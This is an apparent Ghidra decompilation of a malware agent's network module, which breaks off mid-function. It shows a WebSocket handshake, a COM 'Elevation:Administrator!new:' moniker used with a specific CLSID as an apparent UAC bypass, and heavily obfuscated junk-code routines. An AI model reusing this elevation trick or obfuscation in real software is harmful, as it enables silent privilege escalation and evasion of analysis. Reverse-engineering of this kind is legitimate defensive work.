/*
 * agent/net/websocket.c
 * Ghidra 12.2 pseudo-C (NOT compilable). Module/file names are reconstructed, not original.
 * functions: 13   range: 0x1400401f0 - 0x140056fb0
 *
 * decrypted strings in this module:
 *   0x140056f60  "\explorer.exe"
 */

/* ---- FUN_1400401f0 @ 0x1400401f0 ---- */
void FUN_1400401f0(int param_1)

{
  Sleep(param_1 * 1000);
  return;
}

/* ---- websocket_handshake @ 0x140040210 ---- */
void websocket_handshake(LPSTR param_1,int param_2,LPSTR param_3,int param_4)

{
  LPCSTR lpString2;
  LPCSTR lpString2_00;
  
  lpString2 = (LPCSTR)str_1400a1f70() /* "GET / HTTP/1.1\r\nHost: " */;
  lpString2_00 = (LPCSTR)str_1400a1fc0() /* "\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n" */;
  lstrcpynA(param_1,lpString2,param_2);
  lstrcpynA(param_3,lpString2_00,param_4);
  return;
}

/* ---- FUN_140040280 @ 0x140040280 ---- */
undefined1 * FUN_140040280(undefined1 *param_1,undefined1 param_2,longlong param_3)

{
  undefined1 *local_18;
  longlong local_8;
  
  local_18 = param_1;
  local_8 = param_3;
  while (local_8 != 0) {
    *local_18 = param_2;
    local_18 = local_18 + 1;
    local_8 = local_8 + -1;
  }
  return param_1;
}

/* ---- FUN_1400402e0 @ 0x1400402e0 ---- */
undefined1 * FUN_1400402e0(undefined1 *param_1,undefined1 *param_2,longlong param_3)

{
  undefined1 *local_28;
  undefined1 *local_20;
  longlong local_10;
  
  local_28 = param_2;
  local_20 = param_1;
  local_10 = param_3;
  while (local_10 != 0) {
    *local_20 = *local_28;
    local_28 = local_28 + 1;
    local_20 = local_20 + 1;
    local_10 = local_10 + -1;
  }
  return param_1;
}

/* ---- FUN_140040350 @ 0x140040350 ---- */
undefined1 * FUN_140040350(undefined1 *param_1,undefined1 *param_2,longlong param_3)

{
  undefined1 *local_28;
  undefined1 *local_20;
  longlong local_18;
  
  local_28 = param_2;
  local_20 = param_1;
  local_18 = param_3;
  if (param_1 < param_2) {
    while (local_18 != 0) {
      *local_20 = *local_28;
      local_28 = local_28 + 1;
      local_20 = local_20 + 1;
      local_18 = local_18 + -1;
    }
  }
  else {
    local_28 = param_2 + param_3;
    local_20 = param_1 + param_3;
    local_18 = param_3;
    while (local_18 != 0) {
      local_20[-1] = local_28[-1];
      local_28 = local_28 + -1;
      local_20 = local_20 + -1;
      local_18 = local_18 + -1;
    }
  }
  return param_1;
}

/* ---- FUN_140040430 @ 0x140040430 ---- */
int FUN_140040430(longlong param_1,longlong param_2,ulonglong param_3)

{
  ulonglong local_38;
  
  local_38 = 0;
  while( true ) {
    if (param_3 <= local_38) {
      return 0;
    }
    if (*(char *)(param_1 + local_38) != *(char *)(param_2 + local_38)) break;
    local_38 = local_38 + 1;
  }
  return (uint)*(byte *)(param_1 + local_38) - (uint)*(byte *)(param_2 + local_38);
}

/* ---- FUN_1400404d0 @ 0x1400404d0 ---- */
undefined4 FUN_1400404d0(short *param_1,undefined8 param_2,int param_3,undefined8 *param_4)

{
  ulonglong uVar1;
  undefined4 local_27c;
  int local_278;
  ulonglong local_270;
  undefined8 local_260;
  short *local_258;
  undefined4 *local_250;
  undefined8 local_248;
  undefined8 *local_240;
  undefined4 local_238 [5];
  int local_224;
  short local_208 [260];
  
  local_260 = 0;
  local_27c = 0x80004005;
  local_258 = param_1;
  local_248 = param_2;
  local_240 = param_4;
  uVar1 = FUN_1400023c0((longlong)param_1);
  if (uVar1 < 0x41) {
    local_250 = local_238;
    for (local_270 = 0; local_270 < 0x30; local_270 = local_270 + 1) {
      *(undefined1 *)((longlong)local_250 + local_270) = 0;
    }
    local_238[0] = 0x30;
    local_278 = param_3;
    if (param_3 == 0) {
      local_278 = 4;
    }
    local_224 = local_278;
    FUN_1400405f0(local_208);
    FUN_140040670(local_208,local_258);
    local_27c = (*DAT_1400c3898)(local_208,local_238,local_248,&local_260);
  }
  *local_240 = local_260;
  return local_27c;
}

/* ---- FUN_1400405f0 @ 0x1400405f0 ---- */
void FUN_1400405f0(short *param_1)

{
  wchar_t wVar1;
  wchar_t *local_18;
  wchar_t *local_10;
  
  local_18 = L"Elevation:Administrator!new:";
  if (param_1 != (short *)0x0) {
    local_10 = param_1;
    do {
      wVar1 = *local_18;
      *local_10 = wVar1;
      local_18 = local_18 + 1;
      local_10 = local_10 + 1;
    } while (wVar1 != L'\0');
  }
  return;
}

/* ---- FUN_140040670 @ 0x140040670 ---- */
void FUN_140040670(short *param_1,short *param_2)

{
  short sVar1;
  short *local_20;
  short *local_10;
  
  if ((param_1 != (short *)0x0) && (param_2 != (short *)0x0)) {
    for (local_20 = param_1; local_10 = param_2, *local_20 != 0; local_20 = local_20 + 1) {
    }
    do {
      sVar1 = *local_10;
      *local_20 = sVar1;
      local_20 = local_20 + 1;
      local_10 = local_10 + 1;
    } while (sVar1 != 0);
  }
  return;
}

/* ---- FUN_140040700 @ 0x140040700 ---- */
undefined4 FUN_140040700(undefined8 param_1)

{
  undefined1 auVar1 [16];
  undefined1 auVar2 [16];
  undefined1 auVar3 [16];
  undefined1 auVar4 [16];
  undefined1 auVar5 [16];
  undefined1 auVar6 [16];
  undefined1 auVar7 [16];
  undefined1 auVar8 [16];
  undefined1 auVar9 [16];
  undefined1 auVar10 [16];
  undefined1 auVar11 [16];
  undefined1 auVar12 [16];
  undefined *puVar13;
  uint uVar14;
  int iVar15;
  longlong lVar16;
  longlong lVar17;
  longlong lVar18;
  longlong lVar19;
  longlong lVar20;
  byte bVar21;
  byte bVar22;
  uint uVar23;
  uint *puVar24;
  ulonglong uVar25;
  ulonglong uVar26;
  ulonglong uVar27;
  int iVar28;
  double *pdVar29;
  undefined1 *puVar30;
  undefined1 *puVar31;
  undefined1 *puVar32;
  uint uVar33;
  uint uVar34;
  undefined8 uVar35;
  ulonglong uVar36;
  ulonglong uVar37;
  uint uVar38;
  undefined8 uVar39;
  longlong *plVar40;
  code *pcVar41;
  undefined8 *puVar42;
  uint uVar43;
  int iVar44;
  bool bVar45;
  undefined1 auStack_328 [16];
  undefined8 local_318;
  undefined4 local_310;
  undefined4 local_30c;
  undefined1 *puStack_308;
  undefined1 *puStack_300;
  undefined1 *puStack_2f8;
  undefined1 *puStack_2f0;
  undefined1 *puStack_2e8;
  undefined1 *puStack_2e0;
  undefined1 *puStack_2d8;
  undefined1 *puStack_2d0;
  undefined1 *puStack_2c8;
  undefined1 *puStack_2c0;
  undefined1 *puStack_2b8;
  undefined8 local_2b0;
  undefined1 *local_2a8;
  undefined1 *puStack_2a0;
  undefined1 *puStack_298;
  undefined1 *puStack_290;
  undefined1 *puStack_288;
  undefined8 local_280;
  undefined1 *puStack_278;
  undefined1 *puStack_270;
  undefined1 *puStack_268;
  undefined1 *puStack_260;
  undefined1 *puStack_258;
  undefined1 *puStack_250;
  undefined1 *puStack_248;
  undefined1 *puStack_240;
  undefined1 *puStack_238;
  undefined1 *puStack_230;
  undefined1 *puStack_228;
  undefined1 *puStack_220;
  undefined1 *puStack_218;
  undefined1 *local_210;
  undefined8 local_208;
  undefined8 local_200;
  undefined8 local_1f8;
  int local_1ec;
  undefined4 local_1e8;
  undefined4 local_1e0;
  undefined4 local_1dc;
  longlong *local_1d8;
  uint local_1d0;
  int local_1cc;
  undefined1 uStack_1c0;
  undefined1 uStack_1bc;
  undefined1 uStack_1b8;
  undefined1 uStack_1b4;
  undefined1 uStack_1ac;
  undefined1 uStack_1a4;
  undefined1 uStack_1a0;
  undefined1 uStack_19c;
  undefined1 uStack_194;
  undefined1 uStack_190;
  undefined1 uStack_18c;
  undefined1 uStack_188;
  undefined1 uStack_184;
  undefined1 uStack_180;
  undefined1 uStack_17c;
  undefined1 uStack_178;
  undefined1 uStack_170;
  undefined1 uStack_168;
  undefined1 uStack_164;
  undefined1 uStack_160;
  undefined1 uStack_15c;
  undefined1 uStack_158;
  undefined1 uStack_154;
  undefined1 uStack_14c;
  undefined1 uStack_148;
  undefined1 uStack_140;
  undefined1 uStack_13c;
  undefined1 uStack_138;
  undefined1 uStack_12c;
  undefined1 uStack_128;
  undefined1 uStack_124;
  undefined1 uStack_120;
  undefined1 uStack_11c;
  undefined1 uStack_118;
  undefined1 uStack_114;
  undefined1 uStack_10c;
  undefined1 uStack_108;
  undefined1 uStack_fc;
  undefined1 uStack_f8;
  undefined1 uStack_f0;
  undefined1 uStack_ec;
  undefined1 uStack_e8;
  undefined1 uStack_e4;
  undefined1 uStack_dc;
  undefined1 uStack_d8;
  undefined1 uStack_d0;
  undefined1 uStack_cc;
  undefined1 uStack_c8;
  undefined1 uStack_c0;
  undefined1 uStack_b4;
  undefined1 uStack_b0;
  undefined1 uStack_a8;
  undefined1 uStack_a4;
  undefined1 uStack_9c;
  undefined1 local_98;
  undefined1 local_94;
  undefined1 uStack_90;
  undefined1 local_8c;
  undefined1 local_88;
  undefined1 local_84;
  undefined1 local_7c;
  undefined1 local_78;
  undefined1 local_74;
  undefined1 local_70;
  uint local_6c;
  uint local_68;
  uint local_64;
  uint local_60;
  uint local_5c;
  uint local_58;
  uint local_54;
  undefined4 local_50;
  uint local_4c;
  undefined1 local_45;
  uint local_44;
  
  local_4c = (uint)&local_45 ^ 0x3ee47fb6;
  local_50 = 0x91cccb3f;
  local_1e8 = 0xd40ba0cc;
  local_208 = 0x75a7b2aaf78031c3;
  local_200 = DAT_1400a8828;
  local_318 = 0x100bcf4da06c7604;
  local_1e0 = 0x5a194a40;
  local_54 = (uint)&local_45 ^ 0x23beb7c5;
  local_1d0 = (uint)&local_1d0 ^ 0x93eab27a;
  local_44 = (uint)&local_45 ^ 0x5db2a29e;
  local_64 = (uint)&local_64 ^ 0x9cab3e3;
  local_60 = (uint)&local_60 ^ 0x2807a2fc;
  local_5c = (uint)&local_5c ^ 0x7dd2d136;
  local_68 = (uint)&local_68 ^ 0xc81e4393;
  local_6c = (uint)&local_6c ^ 0x576429f5;
  local_58 = (uint)&local_58 ^ 0xdbf0f0cf;
  local_310 = 0xe9b24a9;
  local_1dc = 0xc0000022;
  local_1cc = 0x80004005;
  local_30c = 0;
  local_1d8 = (longlong *)0x0;
  local_1f8 = param_1;
  local_1ec = (*DAT_1400c3830)(DAT_1400a8828,2);
  puVar32 = auStack_328;
  uVar14 = local_44 ^ (uint)&local_45 ^ 0x29795583;
  uVar23 = uVar14 + 0x2e700b2d;
  local_70 = (uVar23 + (uVar14 ^ uVar23) * 0x2e700b2d >> 10 & 1) == 0;
  if (!(bool)local_70) {
    uVar14 = 0;
    do {
      uVar14 = uVar14 + 1;
    } while (uVar14 < ((uint)&local_45 & 3) + 1);
    local_74 = 0;
  }
  uVar14 = local_44 ^ (uint)&local_45 ^ 0x2e5c769f;
  uVar23 = uVar14 + 0x2e0d2901;
  local_78 = (uVar23 + (uVar14 ^ uVar23) * 0x2e0d2901 >> 0xb & 1) == 0;
  if (!(bool)local_78) {
    uVar26 = (ulonglong)(((uint)&local_45 & 3) + 1);
    uVar14 = local_54 + 0x5ee19714 ^ 0x1ccf14d6;
    uVar23 = local_54 + 0x5ee19714 ^ 0x1ccf14d6;
    uVar43 = 0;
    puVar31 = auStack_328;
    if ((uVar14 * 0x741e1800 | uVar14 * 0x422e83c3 >> 0x15) !=
        (uVar23 * 0x741e1800 | uVar23 * 0x422e83c3 >> 0x15)) {
      local_2b0 = 0x140040a73;
      uVar43 = 0;
      puVar31 = auStack_328;
    }
    do {
      uVar23 = (uint)&local_45;
      uVar14 = local_4c ^ uVar23 ^ 0x55a091f6;
      uVar14 = DAT_1400c3820 + uVar14 + 0x71955a82 + (uVar14 ^ uVar14 + 0x71955a82) * 0x71955a83;
      bVar21 = (byte)DAT_1400c3820 ^ (byte)&local_45;
      bVar45 = ((ulonglong)
                ((uVar23 << (bVar21 & 0x1f) | uVar23 >> 0x20 - (bVar21 & 0x1f)) ^
                (local_4c << (bVar21 & 0x1f) | local_4c >> 0x20 - (bVar21 & 0x1f))) * 0xb56d7cd3) %
               0xfff1 == ((ulonglong)
                          ((uVar23 ^ local_4c) << (bVar21 & 0x1f) |
                          (uVar23 ^ local_4c) >> 0x20 - (bVar21 & 0x1f)) * 0xb56d7cd3) % 0xfff1;
      if ((((local_4c ^ uVar23) + 0x89563d12 ^ 0x211b) * 0x56e04800 >> 0xd & 1) == 0) {
        bVar45 = bVar45 && ((local_4c ^ 0x682a021d) * 0x5348aa80 ^
                           (local_4c ^ 0x682a021d) * -0x41596eab >> 0xd) ==
                           ((local_4c ^ 0x682a021d) * 0x5348aa80 ^
                           (local_4c ^ 0x682a021d) * -0x41596eab >> 0xd);
      }
      puVar32 = puVar31;
      DAT_1400c3820 = uVar14;
      if (!(bool)((bVar45 | ((local_4c ^ 0xe4ea367e) * -0x792bd80 ^
                            (local_4c ^ 0xe4ea367e) * 0x55f0da85 >> 0xd) ==
                            ((local_4c ^ 0xe4ea367e) * -0x792bd80 ^
                            (local_4c ^ 0xe4ea367e) * 0x55f0da85 >> 0xd) + 1) &
                 (bVar45 | ((local_4c ^ 0x9d2aecf0) * 0x63c20b80 ^
                           (local_4c ^ 0x9d2aecf0) * -0x4b387be9 >> 0xd) ==
                           ((local_4c ^ 0x9d2aecf0) * 0x63c20b80 ^
                           (local_4c ^ 0x9d2aecf0) * -0x4b387be9 >> 0xd)))) {
        *(undefined8 *)(puVar31 + -8) = 0x140040c52;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        puVar24 = (uint *)(puVar31 + lVar16);
        *(undefined8 *)(puVar31 + lVar16 + -8) = 0x140040c62;
        lVar17 = FUN_1400a69b0();
        lVar17 = -lVar17;
        pdVar29 = (double *)(puVar31 + lVar17 + lVar16);
        *(undefined8 *)(puVar31 + lVar17 + lVar16 + -8) = 0x140040c72;
        lVar18 = FUN_1400a69b0();
        lVar18 = -lVar18;
        *puVar24 = 0x5f95dbbd;
        uVar14 = (*puVar24 ^ 0x478b4cb1) * -0x61c8864f;
        uVar14 = uVar14 ^ uVar14 >> 7;
        *pdVar29 = (double)(int)uVar14;
        *puVar24 = (uint)(longlong)*pdVar29;
        puVar31[lVar18 + lVar17 + lVar16] = 0x4b;
        puVar31[lVar18 + lVar17 + lVar16 + 1] = 0x62;
        puVar31[lVar18 + lVar17 + lVar16 + 2] = 0x3d;
        puVar31[lVar18 + lVar17 + lVar16 + 3] = 0xb;
        uVar35 = CONCAT44(uVar14,uVar14);
        *(undefined8 *)(puVar31 + lVar18 + lVar17 + lVar16 + -8) = 0x140040ccc;
        lVar19 = FUN_1400a69b0();
        puVar32 = puVar31 + -lVar19 + lVar18 + lVar17 + lVar16;
        *(undefined8 *)(puVar31 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
      }
      uVar43 = uVar43 + 1;
      local_7c = uVar43 < (uint)uVar26;
      puVar31 = puVar32;
    } while ((bool)local_7c);
    local_280 = 0x140040d30;
    local_7c = 0;
  }
  puVar13 = PTR_FUN_1400a81d8;
  local_6c = (int)&local_6c + 0xe415be4d;
  *(undefined8 *)(puVar32 + -0x28) = 0x140040e0c;
  local_1cc = (*(code *)puVar13)(L"{3E5FC7F9-9A51-4367-9063-A120244FBEC7}",&DAT_1400a88f0,4,
                                 &local_1d8);
  local_84 = ((local_44 ^ (uint)&local_45 ^ 0xb1ed09) * 0x6eeba151 >> 0xd & 1) == 0;
  if (!(bool)local_84) {
    uVar14 = 0;
    do {
      uVar14 = uVar14 + 1;
    } while (uVar14 < ((uint)&local_45 & 3) + 1);
    local_88 = 0;
  }
  local_58 = (int)&local_58 + 0x60092011;
  uVar14 = local_44 ^ (uint)&local_45 ^ 0xdb9872bf;
  uVar23 = uVar14 + 0xc492666a;
  local_8c = (uVar23 + (uVar14 ^ uVar23) * -0x3b6d9995 >> 5 & 1) == 0;
  puVar31 = puVar32;
  if (!(bool)local_8c) {
    local_210 = &LAB_140040fa9;
    uVar14 = 0;
    do {
      uVar14 = uVar14 + 1;
      uStack_90 = uVar14 < ((uint)&local_45 & 3) + 1;
    } while ((bool)uStack_90);
    uVar43 = (uint)&local_45;
    uVar14 = local_4c ^ uVar43 ^ 0x50b6e664;
    uVar23 = local_4c ^ uVar43 ^ 0x83918433;
    lVar16 = (ulonglong)local_4c +
             (ulonglong)(uVar23 + 0x9798f639 + (uVar23 ^ uVar23 + 0x9798f639) * -0x686709c7 & 0x3ff)
             * 0x3001;
    uVar26 = (((ulonglong)&local_45 & 0xffffffff) +
             (ulonglong)((uVar14 * -0x2983af80 ^ uVar14 * -0x1853075f >> 0xd) & 0x3ff) * 0x3001) * 7
    ;
    uVar36 = uVar26 % 0x3001 + lVar16 * 8 + ((ulonglong)(lVar16 * 8) / 0x3001) * -0x3001;
    auVar1._8_8_ = 0;
    auVar1._0_8_ = uVar36;
    bVar45 = (uVar26 + lVar16 * 8) % 0x3001 ==
             uVar36 + SUB168(auVar1 * ZEXT816(0x55538e425e9e1),8) * -0x3001;
    uVar14 = local_4c ^ 0xb3382435;
    uVar23 = local_4c ^ 0xb3382435;
    uVar43 = (local_4c ^ uVar43 ^ 0x82134aaf) * 0x723f0f99;
    if (((uVar43 >> 0x1d ^ uVar43 >> 9) & 1) == 0) {
      bVar45 = bVar45 && uVar14 + 0xe0860708 + (uVar14 ^ uVar14 + 0xe0860708) * -0x1f79f8f7 ==
                         uVar23 + 0xe0860708 + (uVar23 ^ uVar23 + 0xe0860708) * -0x1f79f8f7;
    }
    uVar14 = local_4c + 0xbbe3aa0 ^ 0xc932989d;
    uVar23 = local_4c + 0xbbe3aa0 ^ 0xc932989d;
    if (!(bool)((bVar45 | (uVar14 * 0x6511e800 | uVar14 * -0x3d735dc3 >> 0x15) ==
                          (uVar23 * 0x6511e800 | uVar23 * -0x3d735dc3 >> 0x15) + 1) &
               (bVar45 | ((local_4c ^ 0x9238abac) * 0x20c88a80 ^
                         (local_4c ^ 0x9238abac) * 0x419115 >> 0xd) ==
                         ((local_4c ^ 0x9238abac) * 0x20c88a80 ^
                         (local_4c ^ 0x9238abac) * 0x419115 >> 0xd)))) {
      *(undefined8 *)(puVar32 + -8) = 0x14004121c;
      lVar16 = FUN_1400a69b0();
      lVar16 = -lVar16;
      puVar24 = (uint *)(puVar32 + lVar16);
      *(undefined8 *)(puVar32 + lVar16 + -8) = 0x14004122c;
      lVar17 = FUN_1400a69b0();
      lVar17 = -lVar17;
      pdVar29 = (double *)(puVar32 + lVar17 + lVar16);
      *(undefined8 *)(puVar32 + lVar17 + lVar16 + -8) = 0x14004123c;
      lVar18 = FUN_1400a69b0();
      lVar18 = -lVar18;
      *puVar24 = 0xe1a372ef;
      uVar14 = (*puVar24 ^ 0x46ea71fb) * -0x61c8864f;
      uVar14 = uVar14 ^ uVar14 >> 7;
      *pdVar29 = (double)(int)uVar14;
      *puVar24 = (uint)(longlong)*pdVar29;
      puVar32[lVar18 + lVar17 + lVar16] = 0x4d;
      puVar32[lVar18 + lVar17 + lVar16 + 1] = 0x15;
      puVar32[lVar18 + lVar17 + lVar16 + 2] = 0x6d;
      puVar32[lVar18 + lVar17 + lVar16 + 3] = 0x1f;
      uVar35 = CONCAT44(uVar14,uVar14);
      *(undefined8 *)(puVar32 + lVar18 + lVar17 + lVar16 + -8) = 0x140041296;
      lVar19 = FUN_1400a69b0();
      puVar31 = puVar32 + -lVar19 + lVar18 + lVar17 + lVar16;
      *(undefined8 *)(puVar32 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
    }
  }
  uVar14 = local_44 ^ (uint)&local_45 ^ 0x4bc09f40;
  uVar23 = uVar14 + 0x6a593443;
  local_94 = (uVar23 + (uVar14 ^ uVar23) * 0x6a593443 >> 0x11 & 1) == 0;
  puVar32 = puVar31;
  if (!(bool)local_94) {
    uVar14 = 0;
    do {
      uVar14 = uVar14 + 1;
      local_98 = uVar14 < ((uint)&local_45 & 3) + 1;
    } while ((bool)local_98);
    uVar43 = (uint)&local_45;
    uVar14 = local_4c ^ uVar43 ^ 0x1aa6efff;
    uVar38 = DAT_1400c3820 + uVar14 + 0xfd1564de + (uVar14 ^ uVar14 + 0xfd1564de) * -0x2ea9b21;
    bVar21 = (byte)DAT_1400c3820 ^ (byte)&local_45;
    bVar45 = ((ulonglong)
              ((local_4c << (bVar21 & 0x1f) | local_4c >> 0x20 - (bVar21 & 0x1f)) ^
              (local_4c << (bVar21 & 0x1f) | local_4c >> 0x20 - (bVar21 & 0x1f))) * 0xb47f2de3) %
             0xfff1 == ((ulonglong)(0 << (bVar21 & 0x1f) | 0U >> 0x20 - (bVar21 & 0x1f)) *
                       0xb47f2de3) % 0xfff1;
    uVar14 = local_4c ^ 0x627d8a16;
    uVar23 = local_4c ^ 0x627d8a16;
    uVar43 = local_4c ^ uVar43 ^ 0x7069ffa6;
    if ((uVar43 + 0x4e5d551d + (uVar43 ^ uVar43 + 0x4e5d551d) * 0x4e5d551d >> 0xf & 1) == 0) {
      bVar45 = bVar45 && uVar14 + 0x524419b7 + (uVar14 ^ uVar14 + 0x524419b7) * 0x524419b7 ==
                         uVar23 + 0x524419b7 + (uVar23 ^ uVar23 + 0x524419b7) * 0x524419b7;
    }
    uVar14 = local_4c ^ 0x35f0a135;
    uVar23 = local_4c ^ 0x35f0a135;
    uVar43 = local_4c + 0xb77d54e6 ^ 0x28885a20;
    uVar33 = local_4c + 0xb77d54e6 ^ 0x28885a20;
    DAT_1400c3820 = uVar38;
    if (!(bool)((bVar45 | uVar14 + 0xe6880b83 + (uVar14 ^ uVar14 + 0xe6880b83) * -0x1977f47d ==
                          uVar23 + 0xe6880b84 + (uVar23 ^ uVar23 + 0xe6880b83) * -0x1977f47d) &
               (bVar45 | (uVar43 * -0x5789c800 | uVar43 * -0x600af139 >> 0x15) ==
                         (uVar33 * -0x5789c800 | uVar33 * -0x600af139 >> 0x15)))) {
      *(undefined8 *)(puVar31 + -8) = 0x140041595;
      lVar16 = FUN_1400a69b0();
      lVar16 = -lVar16;
      puVar24 = (uint *)(puVar31 + lVar16);
      *(undefined8 *)(puVar31 + lVar16 + -8) = 0x1400415a5;
      lVar17 = FUN_1400a69b0();
      lVar17 = -lVar17;
      pdVar29 = (double *)(puVar31 + lVar17 + lVar16);
      *(undefined8 *)(puVar31 + lVar17 + lVar16 + -8) = 0x1400415b5;
      lVar18 = FUN_1400a69b0();
      lVar18 = -lVar18;
      *puVar24 = 0xb8198930;
      uVar14 = (*puVar24 ^ 0x1195c9a4) * -0x61c8864f;
      uVar14 = uVar14 ^ uVar14 >> 7;
      *pdVar29 = (double)(int)uVar14;
      *puVar24 = (uint)(longlong)*pdVar29;
      puVar31[lVar18 + lVar17 + lVar16] = 0x6b;
      puVar31[lVar18 + lVar17 + lVar16 + 1] = 0x52;
      puVar31[lVar18 + lVar17 + lVar16 + 2] = 0x74;
      puVar31[lVar18 + lVar17 + lVar16 + 3] = 0x29;
      uVar35 = CONCAT44(uVar14,uVar14);
      *(undefined8 *)(puVar31 + lVar18 + lVar17 + lVar16 + -8) = 0x14004160f;
      lVar19 = FUN_1400a69b0();
      puVar32 = puVar31 + -lVar19 + lVar18 + lVar17 + lVar16;
      *(undefined8 *)(puVar31 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
    }
  }
  uVar23 = (uint)&local_45;
  uVar14 = local_4c ^ uVar23 ^ 0xeb5843c6;
  uVar43 = local_4c ^ uVar23 ^ 0xeb5843c6;
  bVar45 = uVar14 + 0x5e33e7db + (uVar14 ^ uVar14 + 0x5e33e7db) * 0x5e33e7db ==
           uVar43 + 0x5e33e7db + (uVar43 ^ uVar43 + 0x5e33e7db) * 0x5e33e7db;
  uVar14 = local_4c ^ 0x12fe1e48;
  uVar43 = local_4c ^ 0x12fe1e48;
  uVar23 = local_4c ^ uVar23 ^ 0x27cf1bb7;
  if ((uVar23 + 0xcb765692 + (uVar23 ^ uVar23 + 0xcb765692) * -0x3489a96d >> 0x15 & 1) == 0) {
    bVar45 = bVar45 && uVar14 + 0xdf016167 + (uVar14 ^ uVar14 + 0xdf016167) * -0x20fe9e99 ==
                       uVar43 + 0xdf016167 + (uVar43 ^ uVar43 + 0xdf016167) * -0x20fe9e99;
  }
  uVar14 = local_4c + 0xf9f5baa3 ^ 0x64e7a7a5;
  uVar23 = local_4c + 0xf9f5baa3 ^ 0x64e7a7a5;
  puVar31 = puVar32;
  if (!(bool)((bVar45 | ((local_4c ^ 0xa3fddebc) * -0x5a5a6080 ^
                        (local_4c ^ 0xa3fddebc) * 0x614b4b3f >> 0xd) ==
                        ((local_4c ^ 0xa3fddebc) * -0x5a5a6080 ^
                        (local_4c ^ 0xa3fddebc) * 0x614b4b3f >> 0xd) + 1) &
             (bVar45 | (uVar14 * -0x6f17c800 | uVar14 * -0x62ede2f9 >> 0x15) ==
                       (uVar23 * -0x6f17c800 | uVar23 * -0x62ede2f9 >> 0x15)))) {
    *(undefined8 *)(puVar32 + -8) = 0x1400417cf;
    lVar16 = FUN_1400a69b0();
    lVar16 = -lVar16;
    puVar24 = (uint *)(puVar32 + lVar16);
    *(undefined8 *)(puVar32 + lVar16 + -8) = 0x1400417df;
    lVar17 = FUN_1400a69b0();
    lVar17 = -lVar17;
    pdVar29 = (double *)(puVar32 + lVar17 + lVar16);
    *(undefined8 *)(puVar32 + lVar17 + lVar16 + -8) = 0x1400417ef;
    lVar18 = FUN_1400a69b0();
    lVar18 = -lVar18;
    *puVar24 = 0x8578d684;
    uVar14 = (*puVar24 ^ 0xfd12c94d) * -0x61c8864f;
    uVar14 = uVar14 ^ uVar14 >> 7;
    *pdVar29 = (double)(int)uVar14;
    *puVar24 = (uint)(longlong)*pdVar29;
    puVar32[lVar18 + lVar17 + lVar16] = 0x27;
    puVar32[lVar18 + lVar17 + lVar16 + 1] = 0x78;
    puVar32[lVar18 + lVar17 + lVar16 + 2] = 0x5b;
    puVar32[lVar18 + lVar17 + lVar16 + 3] = 0x37;
    uVar35 = CONCAT44(uVar14,uVar14);
    *(undefined8 *)(puVar32 + lVar18 + lVar17 + lVar16 + -8) = 0x140041849;
    lVar19 = FUN_1400a69b0();
    puVar31 = puVar32 + -lVar19 + lVar18 + lVar17 + lVar16;
    *(undefined8 *)(puVar32 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
  }
  iVar28 = local_1cc;
  local_68 = (int)&local_68 + 0x16fe41e9;
  local_2a8 = &LAB_14004187b;
  uVar14 = local_44 ^ (uint)&local_45 ^ 0xde7301e8;
  uStack_9c = ((uVar14 * -0x1f829c80 ^ uVar14 * -0x543f0539 >> 0xd) >> 7 & 1) == 0;
  if (!(bool)uStack_9c) {
    uVar14 = 0;
    do {
      uVar14 = uVar14 + 1;
    } while (uVar14 < ((uint)&local_45 & 3) + 1);
    puStack_258 = &LAB_14004197f;
  }
  uVar14 = local_44 ^ (uint)&local_45 ^ 0xeeabc97;
  uVar23 = uVar14 + 0xa01a2ff0;
  uStack_a4 = (uVar23 + (uVar14 ^ uVar23) * -0x5fe5d00f >> 0x1d & 1) == 0;
  puVar32 = puVar31;
  if (!(bool)uStack_a4) {
    uVar14 = 0;
    do {
      uVar14 = uVar14 + 1;
      uStack_a8 = uVar14 < ((uint)&local_45 & 3) + 1;
    } while ((bool)uStack_a8);
    iVar15 = (uint)&local_45 * 0x9e37;
    uVar23 = iVar15 + 0x8800;
    uVar14 = iVar15 + 0x2d36;
    bVar45 = ((uVar23 ^ (uVar23 & 0xffff) >> 7) * 0xf301 + 0xf124 & 0xffff) ==
             ((uVar14 ^ (uVar14 & 0xffff) >> 7) * 0xf301 + 0x6574 & 0xffff);
    uVar14 = local_4c ^ 0x139c710;
    uVar23 = local_4c ^ 0x139c710;
    uVar43 = local_4c ^ (uint)&local_45 ^ 0x476716ba;
    if ((uVar43 + 0xf81486 + (uVar43 ^ uVar43 + 0xf81486) * 0xf81487 >> 0x1a & 1) == 0) {
      bVar45 = bVar45 && uVar14 + 0x684ec731 + (uVar14 ^ uVar14 + 0x684ec731) * 0x684ec731 ==
                         uVar23 + 0x684ec731 + (uVar23 ^ uVar23 + 0x684ec731) * 0x684ec731;
    }
    uVar14 = local_4c + 0x4abb594a ^ 0x2df803b6;
    uVar23 = local_4c + 0x4abb594a ^ 0x2df803b6;
    if (!(bool)((bVar45 | ((local_4c ^ 0x6e199211) * 0x1830c880 ^
                          (local_4c ^ 0x6e199211) * 0x1c306191 >> 0xd) ==
                          ((local_4c ^ 0x6e199211) * 0x1830c880 ^
                          (local_4c ^ 0x6e199211) * 0x1c306191 >> 0xd) + 1) &
               (bVar45 | (uVar14 * 0x1ad7e800 | uVar14 * 0x67435afd >> 0x15) ==
                         (uVar23 * 0x1ad7e800 | uVar23 * 0x67435afd >> 0x15)))) {
      *(undefined8 *)(puVar31 + -8) = 0x140041c41;
      lVar16 = FUN_1400a69b0();
      lVar16 = -lVar16;
      puVar24 = (uint *)(puVar31 + lVar16);
      *(undefined8 *)(puVar31 + lVar16 + -8) = 0x140041c51;
      lVar17 = FUN_1400a69b0();
      lVar17 = -lVar17;
      pdVar29 = (double *)(puVar31 + lVar17 + lVar16);
      *(undefined8 *)(puVar31 + lVar17 + lVar16 + -8) = 0x140041c61;
      lVar18 = FUN_1400a69b0();
      lVar18 = -lVar18;
      *puVar24 = 0xb378b7ad;
      uVar14 = (*puVar24 ^ 0x4bf027c0) * -0x61c8864f;
      uVar14 = uVar14 ^ uVar14 >> 7;
      *pdVar29 = (double)(int)uVar14;
      *puVar24 = (uint)(longlong)*pdVar29;
      puVar31[lVar18 + lVar17 + lVar16] = 0x4f;
      puVar31[lVar18 + lVar17 + lVar16 + 1] = 1;
